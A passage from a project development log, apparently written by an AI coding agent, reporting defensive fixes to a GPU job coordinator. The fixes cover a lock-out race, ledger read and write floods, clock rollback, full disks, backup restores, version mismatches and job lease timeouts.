  - Side by side on the same ledger: old code, 5 escape bytes in the output; new code, 0.
- **Honest limits:** this covers our own text views. If you pipe `--json` into another program that decodes and prints it, that program needs the same care. Nothing needs doing on your side; no coordinator is running yet.

**What you learned**
1. **Text can be a command.** A terminal reads certain invisible characters (starting with ESC) as instructions: clear the screen, move the cursor, change the window title. Printing text from a stranger is like letting them type on your keyboard for a moment.
2. **Ask "who wrote this?" for every line you print.** The review queue felt like a private, operator-only page, but most of what it shows (the answers) was written by rigs. "Only I can see it" isn't the same as "only I wrote it".
3. **Show it, don't hide it.** We replace the dangerous characters with `?` instead of deleting them, so a tampered answer still *looks* tampered. Quietly cleaning it up would hide the evidence.
4. **One choke point beats many patches.** Instead of cleaning each field, each view passes its finished lines through one function. A field someone adds next month is covered automatically, and one test can check the whole view at once.

## 2026-11-24 (22:30 UTC): 230 password guesses at once, all checked (0.5.62)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session did the eleventh "code audit" pass. Earlier passes asked "what if someone sends something nasty?". This one asked a different question: **what if someone sends many things at the same moment?**

**Found, shown really happening** (a real coordinator server on this sandbox, old code)
1. **The lock-out only counted a guess once it had been checked.** The coordinator locks an address out after 10 wrong operator or submitter tokens. But the "is this address locked out?" question is asked when a request *arrives*, and the wrong guess is only counted *after* the token has been compared. If all the guesses arrive at once, every one of them gets past the question before the first one is counted.
2. **Real numbers:** I sent 230 wrong operator tokens over 230 connections at the same moment. **All 230 were checked** (each got "wrong token"), against a limit of 10. The only thing left holding an attacker back was the general "240 requests a minute" speed limit, so roughly 24 times more guesses than intended.

**Shipped (`guess-slot-v1`)**
- **Guess slots.** A request that carries an operator or submitter token now has to take a "slot" before its token is looked at, and gives it back when it's done (after its failure, if any, has been counted). Wrong guesses in the last 10 minutes plus slots in use can never go above 10. A request that can't get a slot is turned away with "too many login attempts at once; try again in a moment", and its token is never compared.
- **Same test afterwards:** 230 wrong tokens at once, **exactly 10 checked**, 220 turned away.
- **Rigs are not affected.** Their keys are long random values nobody can guess, so they don't need slots. 40 rig requests at the same moment all go through. `/health` is still never limited. You using the right token one request at a time is never slowed down (50 in a row tested).
- **Operator health** now counts how many were turned away (`guesses_refused_at_once`).
- **Proof.**
  - 16 new tests, **2,227 total: 2,226 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses).
  - The main tests start a real server and fire real requests at it all at once, because this kind of bug only shows up with real timing. **11 of the new tests fail on the old code**, including both bursts.
  - I broke the new check 15 ways on purpose (forgot to count slots, off by one, never gave a slot back, removed the lock, made rigs take slots, ...); **all 15 were caught.**
  - One older test needed one line changed: the operator health counters gained the new number.
- **Honest limits:** like the rest of the speed limits, this lives in memory (a restart clears it). If one of your tools ever sent more than 10 operator requests at the very same moment, the extra ones would get "try again in a moment"; none of ours do (they send one at a time). No coordinator is running anywhere yet, so nothing needs doing on your side.

**What you learned**
1. **A "race condition"** is a bug that only happens when two or more things happen at the same time. Each request on its own was handled correctly; the bug was in the gap between "check" and "count".
2. **Check-then-act needs a reservation.** Like a restaurant with 10 seats: if you only count people once they've finished eating, 230 can walk in at once. Handing out a seat at the door (the "slot") and taking it back when they leave keeps it at 10.
3. **Some bugs only show up for real.** Ordinary tests send one request after another, so they could never see this. The new tests run a real server and fire everything at once.
4. **Guard what's guessable.** Your operator token is something a person typed, so it's worth guessing; a rig's key is a long random number nobody can guess. Putting the strict rule only where it matters keeps it from slowing down the rigs.

## 2026-11-27 (UTC): A big public ledger could stall the rigs (0.5.63)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session did the twelfth "code audit" pass. Earlier passes asked "what if someone sends something nasty?" and "what if many things arrive at once?". This one asked: **what happens once the ledger is big, and anyone can ask to read it?**

**Found, shown really happening** (a real coordinator server on this sandbox, old code, a ledger filled with 100,000 finished jobs: roughly two months of two rigs finishing one job a minute)
1. **The public ledger page sent everything, every time.** `GET /v1/ledger` needs no password, and each reply held every result ever accepted (20 MB) and re-ran the whole "do the books add up?" check. One reply took **0.86 seconds** of the coordinator's time.
2. **One visitor, staying inside the speed limit, stalled the rigs.** The limit is 240 requests a minute per address. Asking 4 times a second is exactly that, and it's already more work than the coordinator can do. A rig asking for its next job normally waits 4.7 ms; during the burst it waited up to **7.8 seconds**, and only 6 of the replies got out in 15 seconds (the rest piled up).
3. **Looking up one job read the whole history.** `GET /v1/jobs/{id}` (also public) searched every event ever written to find that job's few. Small now, but it grows forever.

**Shipped (`ledger-pages-v1`)**
- **Pages.** The ledger now comes 100 results at a time (you can ask for up to 1,000), oldest first or newest first. Each reply has a `next_after` value; send it back as `after` to get the next page. The bookmark is "time accepted + job number", so two results accepted in the same second are never skipped or shown twice.
- **The big totals once per 15 minutes.** The point totals and the "books add up" check read the whole ledger, so the public page now takes them once per 15-minute window, the same way it already does for job counts (`totals_taken_at` says when). With your operator token they are always live.
- **Indexes** (like the index at the back of a book) so the database can jump to the right rows instead of reading them all: one for pages, one for a job's history, one for re-check lookups. Older ledgers get them automatically on start.
- **Same server, same burst, afterwards:** each public reply **9 ms** and 20 KB instead of 0.86 s and 20 MB; the rig's waits didn't change at all (worst 8.3 ms). With 500,000 results a reply still takes only 15 ms.
- **Proof.**
  - 40 new tests, **2,267 total: 2,266 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses).
  - **35 of the new tests fail on the old code.**
  - Some tests ask the database itself how it plans to run the public queries and fail if it would read the whole table, so a later change can't quietly bring the slow version back.
  - I broke the new code 19 ways on purpose (wrong page edge, bookmark ignoring the job number, indexes missing, totals live again, ...); **all 19 were caught.**
- **Honest limits:** the first visitor in each 15-minute window still triggers one full check (about 0.4 s at 100,000 results). Your operator health page still reads everything (about 1 s at 100,000), but only you can open it. Thousands of different addresses can still flood any server: before the coordinator is public, put it behind a host with DDoS protection. No coordinator is running anywhere yet, so nothing needs doing on your side.

**What you learned**
1. **Cost per request matters as much as requests per minute.** A speed limit of 240 a minute is safe only if each request is cheap. One 0.86-second request, 4 times a second, is more work than one computer can do.
2. **Pagination** is how big lists are served everywhere (search results, your email): a page at a time, with a bookmark for "where you left off". The bookmark has to be unique, which is why it includes the job number, not just the time.
3. **A database index** works like the index in a book: without it, finding one job means reading every page. It costs a little disk space and makes lookups stay fast however big the ledger gets.
4. **Bugs that only show up later.** With 10 test jobs everything was instant. The problem only appears after months of real work, which is why this pass filled a ledger with 100,000 fake rows on purpose before the rigs ever go live.

## 2026-11-27 (UTC): One rig could grow the ledger forever (0.5.64)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session did the thirteenth "code audit" pass. Last time asked "what does it cost strangers to *read* a big ledger?". This one asked the mirror question: **what can one signed-up rig make the coordinator *write*?**

**Found, shown really happening** (a real coordinator server on this sandbox, old code, two rigs `wk-a` and `wk-b`)
1. **Every refused submission was written down, every time.** When a rig sends a result the coordinator refuses (a job someone else already finished, a job given to another rig, or a "receipt" that doesn't match the job), it adds a line to the permanent audit trail. `wk-b` sent 3,000 of those at `wk-a`'s finished job: **3,000 new lines, 180 bytes each.**
2. **That adds up.** Inside the normal speed limit (240 requests a minute) one rig can add **345,600 lines, about 62 MB, every day, forever.** It can aim them at any job, because job numbers are public and the receipt is checked before "is this your job?".
3. **And it hurts someone else.** With one day of that piled on `wk-a`'s job, the public page for that job (`GET /v1/jobs/{id}`) was **54 MB and took 1.5 seconds** each time anyone opened it.
4. **A slow lookup on every result.** Each time a result is accepted, the coordinator looks up that rig's record to decide how often to re-check it. That lookup read *every* result ever accepted: about 10 ms at 100,000 results, and growing.

**Shipped (`refusal-log-v1`)**
- **Written once.** The same refusal (same job, same rig, same reason) now goes into the audit trail only the first time. Repeats are just counted, in memory.
- **Operator health shows the repeats** (`repeated_refusals`) and warns once a rig has repeated a refused submission 100 times: usually a worker stuck in a retry loop, possibly someone poking at the coordinator. You'd then look at it and revoke it if it keeps on.
- **Nothing changes for honest rigs.** Different rigs, jobs and reasons still each get their own line. A rig re-sending its own accepted result (after a dropped reply) still gets "accepted" and writes nothing. A wrong answer on a job it holds still uses up a try each time.
- **The public job page is capped** at 200 lines (oldest first, so the job's own story comes first) and says how many there are in all (`events_total`). The cap is done inside the database, so even an older ledger that already has a pile on one job answers quickly.
- **New index** (like the index at the back of a book) for "this rig's results", so the per-result lookup reads only that rig's results: **10 ms → 0.2 ms** at 100,000 results.
- **Same server, same flood, afterwards:** 3,000 refused submissions wrote **2 lines** (one per reason) and the database file didn't grow at all. The job page on an old ledger with a day's pile: 0.1 s and a few KB instead of 1.5 s and 54 MB.
- **Reward reports:** the "bad submissions" count now counts different refusals, not repeats. The report format and points are unchanged, and reports rebuilt from older ledgers give exactly the same numbers.
- **Proof.**
  - 19 new tests, **2,286 total: 2,285 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses).
  - One test fires 400 refused submissions at a real server (200 at the very same moment, 200 one after another) and checks that exactly 2 lines were written.
  - **16 of the new tests fail on the old code.**
  - I broke the new code 15 ways on purpose (skipped the "already written?" check, ignored the reason, the rig or the job in that check, stopped counting, removed the cap, showed private events, newest first, no index, warning off by one, ...); **all 15 were caught.**
- **Honest limits:** the repeat count lives in memory (a restart clears the count, not the rule). A rig can still write one line per job and reason (at most 5 per job), once each, so a determined rig could roughly double the ledger once; revoking it stops that. The server's own log (on screen / in your host's logs) still gets one line per refused request; normal log rotation handles that. No coordinator is running anywhere yet, so nothing needs doing on your side.

**What you learned**
1. **Writes are a cost too.** Last pass was about what it costs to *read*; this one is about what someone can make you *store*. Anything a stranger can make you write down, every time they ask, is a disk that eventually fills.
2. **Repeats aren't news.** The first refusal tells you something ("this rig sent a wrong result for job X"). The 10,000th identical one tells you only "it's still doing it", and a counter says that in one number.
3. **One person's spam can land on someone else's page.** The flood was aimed at `wk-a`'s job, so `wk-a`'s public page got slow, not `wk-b`'s. Caps protect the people who didn't cause the problem.
4. **Hot paths deserve indexes.** A lookup that runs on *every* accepted result has to stay fast at a million results, not just at ten. An index turned a whole-table read into a jump straight to one rig's rows.

## 2026-11-27 (UTC): The coordinator trusted its own clock too much (0.5.65)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session did the fourteenth "code audit" pass. Earlier passes asked what *other people* can do to the coordinator. This one asked: **what can the server's own clock do to it?** Everything in the ledger is filed by time: when a job was made, when a result was accepted, which reward period it counts in. And server clocks do move: the internet time service (NTP) corrects them, a virtual machine is restored from a snapshot, a small board with no clock battery boots up thinking it's 1970, 2000, or whenever it was last switched off.

**Found, shown really happening**
1. **A clock set back 3 minutes rewrote "closed" history.** (Coordinator run in-process with a clock I could move, the same way the tests do.) Period 1 was closed, its report signed and a ledger copy shared. Then the clock went back 3 minutes and the next result was filed *inside* period 1. The signed report no longer matched the ledger, and the copy-comparison tool said the operator had back-dated a job and three events. **An honest operator looked exactly like a cheating one.**
2. **A real server started on a ledger 48 days in its future and didn't blink.** (Real uvicorn server, real clock, on this sandbox.) The ledger came from a machine whose clock was ahead; the server started and wrote a new job dated 48 days *before* the newest one already there.
3. **A reboot in the year 2000.** With the clock reset to 2000-01-01 the coordinator started anyway, and a job a crashed rig was holding still had **27 years** left on its lease, so no other rig could ever pick it up.

**Shipped (`ledger-clock-v1`)**
- **Time never goes backwards in the ledger.** The coordinator uses the server clock or the newest time it already wrote, whichever is later. If the clock is set back, it "holds" time at the last written moment until the clock catches up. It still follows the clock *forwards*, because a board that booted on an old date has to catch up when NTP fixes it.
- **Won't start on a clock that's clearly wrong.** More than 5 minutes (`CLOCK_BEHIND_LIMIT_SECONDS`, 300) behind the ledger and it stops with a plain message: both times in UTC, and "fix the clock (`timedatectl`, NTP) and start again". The real server from point 2 now refuses with exactly that message. A brand-new, empty ledger starts at any time.
- **Signing a report is written down.** Before, a quiet ledger had a gap: if the last job was at 9:00 and you signed a report up to 9:15 at 9:17, nothing in the ledger said 9:17 had happened, so a restart with the clock at 9:13 could still file work inside the signed period. Now every signature (from the API or `python -m app.rewards report --sign`) adds an operator-only line to the audit trail, and its time counts.
- **Clock jumps are noticed.** The coordinator compares the server clock with a second "steady" clock that nobody can set. If they disagree by a minute or more (`CLOCK_STEP_WARN_SECONDS`), that's a jump: it's logged, and your health page gets a new `clock` section and a warning in plain words.
- **Your own tools follow the same rule.** Pause/resume, enroll/revoke, ledger-copy export and report signing never write an earlier time either, and refuse (writing nothing) on a clock far behind. Read-only views still work.
- **Proof.**
  - 22 new tests, **2,308 total: 2,307 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses).
  - **17 of the new tests fail on the old code** (the other 5 test the new clock piece on its own).
  - I broke the new code 16 ways on purpose (no holding, holding but forgetting the ledger at start, limit off by one, start check removed, signature not written down, a table left out of "newest time", set-backs not noticed, tools on the raw clock, warning switched off, ...); **all 16 were caught.**
  - Five older tests needed a small change: their pretend ledgers are dated January 2027 and they ran the command-line tools on today's real clock, which is exactly the "clock far behind the ledger" case the new rule refuses. They now give the tools the tests' pretend clock.
- **Honest limits:** the coordinator can't tell a *wrong* clock from a *right* one when it jumps **forwards**. If the clock leaps a day ahead for a moment, work inside that day expires (a rig gets "job expired"), and once it's set back the coordinator holds time for that day until real time catches up. You'll see a warning, but it isn't prevented. And this protects an honest operator from their own clock; it can't stop a dishonest operator from setting any clock they like (that's what shared copies and comparisons are for). No coordinator is running anywhere yet, so nothing needs doing on your side; when one does, keep NTP on.

**What you learned**
1. **A clock is an input, not a fact.** Computers set their clocks from the network and a little battery; both can be wrong. Anything that files records by time should treat the clock like any other thing that can lie.
2. **"Monotonic" means "only goes up".** Computers have two clocks: the wall clock (the date and time, which can be changed) and a monotonic clock (a stopwatch since boot, which can't). Comparing them is how you spot that someone, or something, moved the wall clock.
3. **Order matters more than the exact time.** For a ledger, being a few minutes off is fine; filing something *before* a line you already drew (a signed, shared period) is not. Holding time still until the clock catches up keeps the order right.
4. **Fail loudly at start.** Refusing to start with a clear message is better than starting quietly and filing a year of work in the year 2000.

## 2026-11-28 (UTC): A full disk took the whole coordinator down (0.5.66)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session did the fifteenth "code audit" pass. Last time asked what the server's clock can do to the coordinator; this one asked the same about its **disk**: what happens when the disk under the ledger fills up? On a small box that's easy: logs, backups and one 4 GB model download share that disk.

**Found, shown really happening** (old code, a real coordinator server, its ledger on a real 8 MB ext4 disk made on this sandbox, then filled to the last byte)
1. **Everything stopped, even reading.** Claims, results, the public ledger, your operator health page and `/health` all failed with "disk I/O error". The reason is a SQLite detail: every request opens its own connection to the ledger, and when the last one closes, SQLite deletes two helper files next to the ledger (`-wal` and `-shm`). The next request has to make them again, and on a full disk it can't, so even a simple read fails.
2. **The log blamed the wrong thing.** After the failed write, the code tried to "undo" a change SQLite had already undone, and *that* second error ("cannot rollback - no transaction is active") is what ended up in the log. You'd have gone looking for a bug instead of a full disk.
3. **Rigs lost finished work.** A rig handing in a result got `500` (and every other request a dropped connection). The demo worker only retries when told "slow down" (`429`), so it threw the result away; the job would have been run again later by someone.
4. **No warning first.** The operator health page said "ok" right up to the last byte.

**Shipped (`storage-full-v1`)**
- **Reads keep working on a full disk.** The ledger now keeps one idle connection open for as long as the coordinator runs, so the helper files stay. It never reads, writes or holds a lock, so it gets in nobody's way. Same full disk afterwards: `/health` answers 200, your health page answers 200, and writes politely say "try again later".
- **The real error is the one you see.** The "undo" only runs when there's something to undo, and the first error is always the one passed on.
- **Room is kept for results.** Under 100 MB free (`DISK_RESERVE_MB`) the coordinator stops taking **new** work: new jobs, hidden tests and enrollment codes get `503` "low on storage, try again later" and nothing is written. Rigs can still claim queued jobs and hand in results, so the queue empties instead of freezing. Free some space and it carries on by itself.
- **Early warning.** Under 1 GB free (`DISK_WARN_MB`) your health page warns. It also has a new `storage` section: free MB, ledger size, whether new work is being taken, and how many writes failed or were refused since start. The public `/health` says nothing about the disk, so a stranger can't watch whether filling it is working.
- **A failed save is "try again later", not a crash.** If a write still fails because the disk is full or failing, the rig gets `503` with "come back in 60 s" (nothing half-written), it's counted on your health page, and the log line says so without the error's text (which can contain file paths). Any other database error is still treated as a real error.
- **The worker keeps its result.** `demo_worker.py` now waits and retries a result after `503` (up to 5 tries), and when asking for work gets `503` it prints the coordinator's reason.
- **Proof.**
  - Same real disk, new code: result `503` while full, then `200` for the very same result once space was freed; new jobs refused while low; health 200 throughout; ledger self-check clean.
  - 41 new tests, **2,349 total: 2,348 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses).
  - **20 of the new tests fail on the old code.** Two of them run a coordinator in a separate process that isn't allowed to write past 16 KB in any file (a real "can't write" condition, no special permissions needed, so it runs in CI too): with the idle connection, reads answer 200 and writes 503; without it, even `/health` fails, exactly like the real disk.
  - I broke the new code 17 ways on purpose (no idle connection, old undo, reserve off by one, each of the three "new work" routes left open, I/O errors not counted, worker not retrying, free space read from the wrong folder, error text logged, every database error turned into 503, ...); **all 17 were caught.**
- **Honest limits:** if something else (logs, a model download) fills the disk to zero, writes still have to wait until someone frees space. Nothing is lost or half-written and rigs are told to come back, but the coordinator doesn't delete anything for you. Keeping model files on a different disk from the ledger avoids most of it. No coordinator is running anywhere yet, so nothing needs doing on your side (there's a "good to know" line in USER_TODO).

**What you learned**
1. **"Full" isn't only a write problem.** You'd expect a full disk to stop *saving*. Here it stopped *reading* too, because the database needed to create a small helper file just to look. Small hidden writes are everywhere.
2. **The first error is the one that matters.** When cleanup code fails after the real failure, its error can replace the real one in the log. Good error handling makes sure the original reason survives.
3. **Keep a reserve.** A petrol tank's warning light comes on before it's empty. Refusing new work at 100 MB, while still accepting results, keeps the last bit of room for the things that are already paid for in effort.
4. **"Try again later" is a feature.** A `503` with `Retry-After` tells a rig "not your fault, come back in a minute"; a `500` says "something broke". Picking the right answer lets the worker keep its finished result.

## 2026-11-28 (UTC): Putting an old copy of the ledger back undid security decisions (0.5.67)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session did the sixteenth "code audit" pass. The last two asked what the server's clock and disk can do to the coordinator. This one asked: **what happens when the ledger is restored from a backup?** Disks die and people make mistakes, so one day an older copy of the ledger *will* be put back. Until now there was no backup tool at all, so I tried the ways a person would naturally do it.

**Found, shown really happening** (old code, on this sandbox)
1. **A plain copy of the running ledger was empty.** `cp ledger.sqlite3 backup.sqlite3` while the coordinator ran gave a file with **no rigs and no jobs** in it, and it opened without any error. SQLite writes new things to a side file (`-wal`) first and only folds them into the main file later; `cp` only took the main file.
2. **SQLite's own backup command made a copy anyone on the machine could read.** The ledger holds the answer to every hidden test.
3. **The obvious restore after a crash broke the ledger.** A crash leaves the `-wal` side file behind. Copying the backup over the ledger and starting again made SQLite replay that old side file into the backup: "database disk image is malformed".
4. **Even a correct restore undid your decisions.** On a real coordinator (in-process): a rig revoked after the backup **logged in again**; an enrollment code already used after the backup **registered a second rig**; the notes that said "these hidden tests were shared in a ledger copy" and "this period was signed" were gone (so a revealed test could be reused, and new work filed inside a signed period); and a pause for an incident was lifted.

**Shipped (`backup-restore-v1`)**
- **`python -m app.backup make --out <file>`**: a consistent snapshot while the coordinator keeps running (SQLite's backup API, which includes the side file), owner-only from the first byte, one self-contained file, checked before it gets its real name. It never overwrites anything.
- **`python -m app.backup check <file>`**: is this backup safe to put back? Owner-only, not damaged, and nothing in it but the ledger's own tables. A hidden trigger or view is refused: after a restore it would run *inside* your coordinator (a trigger could, say, copy hidden-test answers somewhere public).
- **`python -m app.backup restore <file>`**: first a dry run that changes nothing and lists what would be lost (results per rig, rigs that must enroll again, signed reports that count work the backup doesn't have). With `--yes` it:
  - only runs when **nothing else has the ledger open**. The coordinator and every operator tool now hold a shared "I'm using this" lock; the restore needs the exclusive one, and nothing can open the ledger while it runs;
  - folds the old ledger's side file into it first, so nothing stale gets replayed;
  - **carries forward what must never be undone**: revocations, the "shared copy" and "signed" notes (with their original times) and a pause;
  - **cancels every enrollment code that was still unused** in the backup (some were used after it; you make new ones);
  - writes down that a restore happened (which backup, what was carried, what was lost) and **keeps the old ledger** next to it, owner-only.
- **Proof.**
  - Same story on the new code: the revoked rig is refused (`403`), the used code is refused, the restore was refused while the coordinator was running.
  - 33 new tests, **2,382 total: 2,381 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses). Four of the new tests replay the old ways failing (empty `cp`, readable SQLite backup, "malformed" after a crash, revoked rig back in); one runs a real crash in a separate process.
  - I broke the new code 17 ways on purpose (backup readable by others, left with a side file, plain file copy, tamper check off, revocations / notes / pause not carried, codes not cancelled, old side file not folded in, no lock in the coordinator or the restore, clock rule ignored, old ledger deleted, restore not written down, ...); **all 17 were caught.**
- **Honest limits:** work accepted after the backup is gone from the restored ledger. The tool tells you how much, per rig, and keeps the replaced ledger so you can look. Rigs that joined after the backup have to enroll again. If the old ledger is gone too (a dead disk), nothing can be carried forward: the tool warns, cancels unused codes, and you'd revoke any bad rig again and check `reports/` for periods you already signed. The "in use" lock works on one Linux or Mac machine, not on Windows or a network drive. No coordinator is running anywhere yet, so nothing needs doing on your side (there's a "good to know" line in USER_TODO).

**What you learned**
1. **A database is more than one file.** SQLite keeps recent changes in a side file (`-wal`). Copy only the main file and you copy the past; leave an old side file next to a different main file and you get a broken database. Use the database's own backup method.
2. **A backup is as secret as the original.** It holds every hidden-test answer and key fingerprint, so it needs the same "only me" permissions, and encryption before it leaves the machine.
3. **Rolling back data can roll back decisions.** "Revoked", "already used", "already published" and "paused" are promises you made to the outside world. Restoring old data must not quietly take them back, so the restore copies them forward.
4. **Don't change a file someone else has open.** The "in use" lock is how the restore knows the coordinator is really stopped, instead of trusting that it is.

## 2026-11-28 (UTC): Older code ran on a newer ledger without a word (0.5.68)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session did the seventeenth "code audit" pass. Last time asked what a restore from a backup can undo. This one asked the same about the **code**: what happens when the ledger and the coordinator come from **different versions**? That happens on every upgrade, and on every rollback ("the new version has a bug, put the old one back"), which is the first thing anyone does after a bad update.

**Found, shown really happening** (on this sandbox, a ledger written by today's code, then opened by older versions of this repo checked out from its own history)
1. **Older code skipped newer rules, silently.** The coordinator from before aimed hidden tests (commit `974ff33`) opened the ledger without a word, gave a hidden test aimed at rig A to rig B, and took new work during an incident pause. The one from just before the pause was added (`3a9bef3`) also took new work during the pause. The 0.5.65 code doesn't take the "in use" lock from last session, so a restore ran while it was still running. None of them could know: nothing in the file said which version wrote it.
2. **Today's code would do the same to a future ledger.** A ledger with one extra rule from a later version (a column today's code has never heard of) opened as if it weren't there.
3. **Two programs upgrading at once crashed.** An old (Phase 1) ledger opened by two programs at the same moment, like the coordinator and an operator tool right after an update: **7 of 80 opens stopped with "duplicate column name"**. Both looked for missing columns, then both added the same one. The upgrade also wasn't one step: stopped halfway, it left some new columns and not others.
4. **A restored ledger could fail to open.** Last session's restore leaves the ledger in SQLite's older "journal mode"; switching it back to the faster WAL mode needs a moment alone. With three programs starting together, **1 in 60 opens stopped with "database is locked"** instead of waiting its turn.

**Shipped (`ledger-format-v1`)**
- **The ledger says which format it is.** A format number (now 1) lives in the file's header (SQLite's `user_version`; 0 means "from before this rule").
- **Code refuses a ledger newer than itself**, before changing a single byte: the coordinator, the operator tools, read-only checks, shared ledger copies and backups. The message says which formats, and that the real way back is restoring a backup made before the upgrade.
- **The upgrade is one step.** New tables, columns, indexes and the format number go in one transaction holding the write lock, and everything is looked at again once the lock is held. A second program waits and finds nothing left to do; a crash leaves the old ledger exactly as it was. Same test after: **0 of 120 opens failed** (and 0 of 90 with three programs at once).
- **The upgrade is written down** (`ledger_format_upgraded`: from, to, rule), at the newest time already in the ledger so it can't move the ledger's clock (last week's clock rule).
- **The WAL switch waits its turn** (up to 10 s, like every other lock). Restored ledger, three programs at once: **0 of 90** failed.
- **The layout is frozen per format.** A fingerprint of every table, column and index is stored for each format, and a test compares a fresh ledger with it. Change the layout without raising the number and the test fails with instructions, so nobody can forget. An upgraded Phase 1 ledger matches a fresh one exactly.
- **`python -m app.ledger_format check --db <ledger>`** (read-only): the ledger's format, whether this code can open it, whether it would upgrade it, and past upgrades. The operator health page and `app.backup check` show the format too.
- **Proof.**
  - Same tests after the fix: the future ledger is refused (file unchanged), the race above passes every time, the restored-ledger race too.
  - 25 new tests, **2,407 total: 2,406 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses). Two of the new tests replay the old failures step by step ("duplicate column name", the future ledger opened), and one runs three real programs upgrading at once.
  - I broke the new code 16 ways on purpose (no refusal on open, refusal only after the WAL switch, read-only or copy checks off, no transaction, no second look under the lock, event at the server's clock, event on a brand-new ledger, number not written, lock kept after a refusal, health without the format, backup check off, no WAL retry, number raised without a fingerprint, off by one, layout not sorted); **all 16 were caught.**
- **Honest limits:** versions from before this one (0.5.67 and older) don't read the number, so they would still open a newer ledger. No coordinator has run for real, so no real ledger was ever made by one of them; just don't start an old version on a ledger. Going back to an older version means restoring a backup made before the upgrade, and work since then is lost (the restore tool tells you how much). Nothing needs doing on your side (there's a "good to know" line in USER_TODO).

**What you learned**
1. **Rolling back code can roll back security.** A "revoked" mark or a pause is only a rule if the code reading it knows about it. Old code reads the same file and simply doesn't see the newer rules.
2. **Data should say what version it is.** A number in the file lets newer code upgrade it and older code say "not mine" instead of guessing. Every file format worth keeping has one (PDFs, Word files, databases).
3. **Check, then act, while holding the lock.** "Is this column missing? Then add it" breaks when two programs both check before either acts. Taking the lock first and checking again under it is the fix, the same idea as two people not both booking the last seat.
4. **Make forgetting impossible.** The format number only works if someone raises it. A test that fails when the layout changes without it turns "remember to" into "can't forget to".

## 2026-11-28 (UTC): An honest AI job longer than a minute was thrown away (0.5.69)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session did the eighteenth "code audit" pass. The last few asked what the clock, the disk, a backup and an old version can do to the coordinator. This one asked a plainer question, the first one the RX 470s will ask: **can an honest rig finish an AI job before the coordinator gives up on it?**

**Found, shown really happening** (old code, an in-process coordinator with the default settings; a fake clock stands in for the time the run takes, no model was run)
1. **The coordinator only waited 60 seconds for any job.** When a rig takes a job it gets a "lease": if no answer comes back before the lease ends, the coordinator assumes the rig crashed and hands the job to someone else. Every lease was `LEASE_SECONDS`, 60 s. But an AI job is allowed to run for up to 300 s (`timeout_s`), and before running it the rig re-checks the whole model file.
2. **Three honest rigs, zero results.** One AI job with a 120 s limit, three rigs in turn, each finishing in 61 s: all three answers were refused ("job is not awaiting a result"), each rig got a "lease timeout" on its record, and the job ended as `failed`.
3. **Honest work showed up as cheating-like behaviour.** If another rig asked for work while the first was still running, it got the job, and the first rig's honest answer was logged as a "result for a job leased to someone else", which the reward report counts as a bad submission. Audits ran into the same wall, so an honest checker on a slow card looked exactly like a rig dodging the audits it was picked for (the warning on your health page).
4. **Impossible jobs were accepted.** A job could be queued with a 10-second deadline and a 300-second run limit.

**Shipped (`lease-fit-v1`)**
- **Each job says how long an honest run may take.** For an AI job that's its own `timeout_s` (60 s if not set) plus about 30 s per GB of the pinned model file for the re-check; if the job's settings can't be read, the longest limit (300 s) is assumed, so a doubt makes the lease longer, never shorter. The CPU demo job says "near-instant" and keeps the plain 60 s lease.
- **The lease is that plus 30 s for the network**, or `LEASE_SECONDS` if that's longer, and never past the job's own deadline (which is signed into the job and can't move).
- **Jobs that can't be finished are refused when they're made.** A job or hidden test whose `ttl_seconds` is shorter than the lease it needs gets "ttl_seconds must be at least N" and nothing is stored. Re-checks copy the original job's window, which already passed. The private hidden-test pool sends 600 s by default, which covers even the slowest case (570 s).
- Nothing else changed: same ledger layout, same signed job, same worker program.
- **Proof.**
  - The same three-rig story on the new code: the first rig's answer is accepted, no lease timeouts. A slow honest rig's reward report shows 0 lease timeouts and 0 bad submissions. A rig that really goes silent still loses the job, just at the end of the longer lease. An auditor taking 100 s of a 120 s limit counts as "completed", not "dropped".
  - 32 new tests, **26 of them fail on the old code**. Five older tests assumed an AI lease ends after 31 s; they now ask the ledger when it really ends.
  - **2,439 tests in total: 2,438 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses).
  - I broke the new code 15 ways on purpose (rule not passed to the claim, `min` instead of `max`, no deadline cap, no grace, grace on CPU jobs, no model re-check time, rounding down, unreadable settings treated as the default, deeply nested settings crashing it, a damaged model list crashing it, the deadline check off by one or missing on either route, the prompt echoed in the error); **all 15 were caught.**
- **Honest limits:** a rig that crashes now holds an AI job longer before another rig gets it (up to about 9.5 minutes in the worst case: an 8 GB model and a 300 s limit). A job handed out again late in its life still only gets what's left of its deadline. "30 s per GB" for re-checking the model file is a guess for a slow disk; the rig will tell us the real number in Phase 3. There's a "good to know" line in USER_TODO; nothing to do now.

**What you learned**
